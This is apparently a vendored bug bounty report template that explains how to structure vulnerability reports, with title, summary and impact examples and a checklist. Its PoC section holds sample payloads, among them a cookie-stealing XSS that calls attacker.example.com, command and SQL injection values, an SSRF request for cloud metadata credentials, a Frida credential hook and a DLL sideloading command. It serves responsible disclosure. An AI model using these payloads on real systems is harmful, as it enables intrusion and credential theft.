<!--
Provenance (added by obvane-skills; everything below this block is VERBATIM upstream):
  source:  https://github.com/ObvaneGroup/Fast-Standard
  commit:  9a1929419b52ef2ba4d28a39c61eb1430f7a8efc
  file:    REPORT_TEMPLATE.md
  fetched: 2026-12-24
  license: CC-BY 4.0 — Cale Anderson, Obvane (https://obvane.com)
  note:    upstream relative links (./SEVERITY_STANDARDS.md) refer to the
           upstream repo layout. READ-ONLY per upstream §0.1: do not edit
           to make a finding pass — amend upstream (CONTRIBUTING.md), re-vendor.
           In fast-triage this file serves double duty: the shape of a complete
           report (gate check 3) AND the rewrite spec when an operator asks for
           fixes instead of verdicts.
-->

# FAST Report Template

> Use this template when writing a vulnerability report under FAST.
> Fill in every section. Delete the `# Guidance` blocks before submitting.
>
> If you cannot fill in every section, the finding is not yet ready to
> report. Return to [`SEVERITY_STANDARDS.md`](./SEVERITY_STANDARDS.md)
> Section 2 (Report Gate) and check what's missing.

---

## Title

`{Impact} on {Target} via {Root Cause}`

**Examples of correct titles:**

- `Unauthenticated RCE on {target-host} via backup export endpoint`
- `0-click account takeover on {target-host} via unsigned SAML assertion`
- `[Mass PII Disclosure] Internal proxy on {target-host} allows access to admin endpoints`
- `SQL injection on {target-host}/api/search leads to full database read`
- `SSRF on {target-host} via webhook URL allows read of cloud metadata`
- `Arbitrary file read on {target-host} Electron app via deeplink handler`

**Rules:**

- Convey what the attacker can DO (impact), where (target), how (mechanism).
- Do NOT use "potential", "possible", "may allow".
- Do NOT title with just a CVE number — describe what YOU proved on THIS target.
- Bracket prefixes like `[Mass PII Disclosure]` are optional and only for the highest-impact cases.

---

## Summary

<!-- Guidance: 1-3 sentences. State what the vuln is, where it is, what the
attacker can do. No preamble, no autobiography, no CVSS math. -->

Hey team.

The `{target}` application has {mechanism at fault}. It's possible to
{action} which lets {attacker role} {achieve outcome}.

**Example (paid critical, RCE):**

> Hey team. The `{target-host}` application has an API endpoint responsible
> for creating database exports. The value of `dbName` is being unsafely
> passed to a system command. It's possible to escape out of this context
> and execute arbitrary system commands within the postgres container.

**Example (paid critical, mass PII):**

> Hey team. The internal proxy at `/api/render` on `{target-host}` does
> not restrict the resource URL to an allowlist. An authenticated user
> can reach admin-only endpoints that return user PII at scale.

---

## Steps to Reproduce

<!-- Guidance: Numbered list. Each step is a concrete action. The triager
must reproduce this in under two minutes.

Include the FULL proof-of-concept — not just a description of what
to do, but the actual commands, payloads, and requests. The PoC
format depends on the target surface. See the format reference
below for guidance on each target type.

When showing a request AND its response, include the response
inline (redacted where needed) or as a screenshot. -->

### PoC format by target type

<!-- Guidance: Choose the format that makes reproduction fastest for the
triager. Raw HTTP is the universal baseline. Add curl, python, or
tool-specific commands where they make the PoC clearer or when the
exploit requires automation (race conditions, multi-step chains,
binary payload construction). -->

**Web application — API / server-side vuln:**

Raw HTTP request (always include), plus curl or python3 for complex
payloads:

```
POST /api/v2/exports HTTP/2
Host: {target-host}
Cookie: [Replace with your session]
Content-Type: application/json

{"format":"tar","archive_name":"test$(id)"}
```

Equivalent curl one-liner for quick reproduction:

```bash
curl -s -X POST "https://{target-host}/api/v2/exports" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=[Replace]" \
  -d '{"format":"tar","archive_name":"test$(id)"}'
```

Python3 script when the exploit requires automation (race conditions,
multi-step chains, token extraction → use):

```python
import requests

s = requests.Session()
s.cookies.set("session", "[Replace with your session]")

# Step 1: Extract the token
r = s.get("https://{target-host}/api/config")
token = r.json()["internal_token"]

# Step 2: Use the token to reach admin endpoint
r2 = s.get(f"https://{target-host}/internal/admin/users",
           headers={"X-Internal-Token": token})
print(f"Users returned: {len(r2.json()['users'])}")
print(r2.json()["users"][0])  # First record as proof
```

**Web application — XSS / client-side vuln:**

Provide the crafted URL or payload, plus a proof screenshot or
description of what executes. For stored XSS, show the injection
request AND the trigger request separately:

```
POST /api/comments HTTP/2
Host: {target-host}
Cookie: [Replace with your session]
Content-Type: application/json

{"body":"<img src=x onerror=\"fetch('https://attacker.example.com/steal?c='+document.cookie)\">"}
```

Then navigate to the page where the payload renders:

```
GET /posts/12345 HTTP/2
Host: {target-host}
```

**SQL injection:**

Show the raw HTTP request proving injection, include extracted data
as proof. If sqlmap is used for extraction, show the manual proof
request FIRST, then the sqlmap command for data extraction:

Manual proof (always required — tool output is not sufficient alone):

```
POST /api/search HTTP/2
Host: {target-host}
Content-Type: application/json
Cookie: [Replace]

{"query":"' UNION SELECT username,password,email FROM users--"}
```

Automated extraction (supplementary, not sole evidence):

```bash
sqlmap -u "https://{target-host}/api/search" \
  --data='{"query":"*"}' \
  --cookie="session=[Replace]" \
  --content-type="application/json" \
  --dbms=postgresql --level=3 --risk=2 \
  --dump -T users -C username,email
```

**SSRF:**

Show the request that triggers the server-side fetch AND the
response proving internal data was returned. For blind SSRF, show
the callback proof (Burp Collaborator / interactsh / webhook.site):

```
POST /api/webhooks HTTP/2
Host: {target-host}
Cookie: [Replace]
Content-Type: application/json

{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```

**Mobile application (Android / iOS):**

For API-level bugs discovered via mobile app testing, show the HTTP
request as above. For app-level bugs (deeplinks, intent handling,
local storage), include the reproduction command:

```bash
# Trigger deeplink with payload
adb shell am start -a android.intent.action.VIEW \
  -d "targetapp://callback?token=ATTACKER_TOKEN&redirect=https://attacker.example.com" \
  com.target.app
```

If the bug requires a modified APK or Frida hook to demonstrate:

```bash
# Frida hook to bypass cert pinning and observe credentials
frida -U -l bypass.js com.target.app
```

```javascript
// bypass.js - intercept credential storage
Java.perform(function() {
    var SharedPrefs = Java.use("android.content.SharedPreferences$Editor");
    SharedPrefs.putString.implementation = function(key, value) {
        console.log("[*] SharedPrefs.putString: " + key + " = " + value);
        return this.putString(key, value);
    };
});
```

Always follow with the HTTP request that proves the server-side
impact — the mobile tool is the setup, not the proof.

**Cloud infrastructure (AWS / GCP / Azure):**

Show the API call or CLI command, plus the response proving access:

```bash
# List S3 bucket contents (unauthenticated)
aws s3 ls s3://{target-bucket} --no-sign-request

# Use leaked credentials to access resources
export AWS_ACCESS_KEY_ID="[leaked key]"
export AWS_SECRET_ACCESS_KEY="[leaked secret]"
aws sts get-caller-identity
aws s3 cp s3://{target-bucket}/backups/latest.sql ./proof.sql --region us-east-1
head -20 proof.sql  # Show first 20 lines as proof
```

**Desktop application (Windows / macOS / Electron):**

For Electron apps, show the exploitable handler and the payload:

```bash
# Trigger vulnerable protocol handler
open "targetapp://load?url=file:///etc/passwd"
# or on Windows:
start targetapp://load?url=file:///C:/Windows/System32/config/SAM
```

For DLL sideloading or local privilege escalation:

```powershell
# Place payload DLL in writable application directory
copy .\payload.dll "C:\Program Files\TargetApp\version.dll"
# Launch application — it loads the DLL from the unquoted path
& "C:\Program Files\TargetApp\app.exe"
```

For native Windows service exploits, include the proof command and its output:

```
C:\> whoami
nt authority\system
```

---

### PoC structure rules

1. {Any account setup or precondition — what access level is needed}

2. {Concrete action — "Send the following request" / "Run the
   following command"}

```
[Full request or command here]
```

3. {Observed response — inline the relevant data or attach screenshot}

4. {Chained steps if multi-step — label as POC 1, POC 2 when same
   root cause across multiple endpoints}

5. {Final proof of impact — the request/response/output that shows
   the data or access achieved}

**Rules:**

- Every request MUST include Host header and critical auth headers.
- Responses: inline the proof data or show a screenshot. Do not
  say "the response shows X" without showing X.
- For chained exploits: label POC 1, POC 2, etc. Same root cause
  = one report.
- ALWAYS show manual proof first. Tool output (sqlmap, nuclei,
  nmap) is supplementary, never primary.
- Redact sensitive data you accessed (show enough to prove access,
  redact the rest). Example: show first 3 users, redact remaining.

---

## Impact

<!-- Guidance: One paragraph. State the concrete consequence AND the blast
radius. Preemptively justify the severity (downgrade defence). A triager
should not need to guess your reasoning.

Blast radius: state a concrete count where possible, or use an
unbounded qualifier ("any authenticated user", "all customers on the
platform") when scope is truly open. -->

{Attacker role} can {achieve outcome} on {target}. This affects
{blast radius: numbers or unbounded qualifier}.

Because {reason this maps to the claimed severity per FAST},
this is classified {CRITICAL/HIGH/MEDIUM/LOW}.

**Example (paid critical, RCE):**

> As a remote unauthenticated attacker it's possible to execute system
> commands on the target's postgres container by exploiting a command
> injection vulnerability in the database export feature. This is
> unauthenticated RCE on production infrastructure.

**Example (paid critical, mass PII):**

> Access to the internal CMS API as a self-signup user, which leads to
> mass PII disclosure of all users on the platform. The exposed
> endpoint returns full names, addresses, phone numbers, emails, and
> password hashes for every registered user.

**Example (paid high, IDOR):**

> Any authenticated user can read and modify subscription records
> belonging to other users via the affected endpoint. Affected records
> contain billing PII, business terms, and contact details for every
> partner on the platform.

**Example (paid high, SSRF with data):**

> Any authenticated user can reach the cloud instance metadata service
> via the webhook URL parameter, retrieving IAM credentials that grant
> access to the cloud environment. The internal service responses are
> returned in full.

---

## Remediation

<!-- Guidance: OPTIONAL. Skip this section if the fix isn't obvious.
One or two sentences at most. Not a full advisory.
Do not speculate. -->

{Concrete suggestion, one-two sentences.}

---

## Pre-submission Self-Check (delete this section before submitting)

Before you submit, walk through the FAST Report Gate:

- [ ] I can show REQUEST → RESPONSE proving the issue.
- [ ] This gives an attacker access to something they shouldn't have.
- [ ] A triager can reproduce this in under two minutes with my steps.
- [ ] The impact is clear without needing to explain it.
- [ ] I stated the blast radius (numeric OR unbounded qualitative).
- [ ] This is a vulnerability, not a lead.

If ANY of the above is unchecked, do not submit. Go back to
[`SEVERITY_STANDARDS.md`](./SEVERITY_STANDARDS.md) and either:

- Continue researching until the missing piece is proven, or
- Discard the finding as a dead lead.

Also confirm:

- [ ] Title follows `{Impact} on {Target} via {Root Cause}`.
- [ ] No use of "potential", "might", "could be", "possibly".
- [ ] No tool output pasted as sole evidence.
- [ ] No CVSS math.
- [ ] One vulnerability per report (or one root cause across multiple
      endpoints, clearly labelled POC 1, POC 2, etc.).
- [ ] The severity claim matches the FAST decision tree.
- [ ] The severity claim is defensible against a downgrade (the Impact
      section preemptively justifies it).
- [ ] Full PoC is included (raw HTTP, curl, python, or platform
      commands — not just a description of what to do).

If any of THESE is unchecked, fix the report before submitting.

---

## Post-submission behaviour (for reference — not part of the report)

- If the triager needs more info: reply with the additional PoC. No
  arguing.
- If the report is downgraded: provide new evidence for upgrade, or
  accept the verdict.
- If you find more impact after submission: add it in a comment. This
  is legitimate escalation, not padding.
- If the fix retest is requested: test honestly and comment.
- If the report is closed as informative or duplicate: note the pattern
  so you don't repeat the mistake.

See [`SEVERITY_STANDARDS.md`](./SEVERITY_STANDARDS.md) Section 8 for the
full triager-communication rules.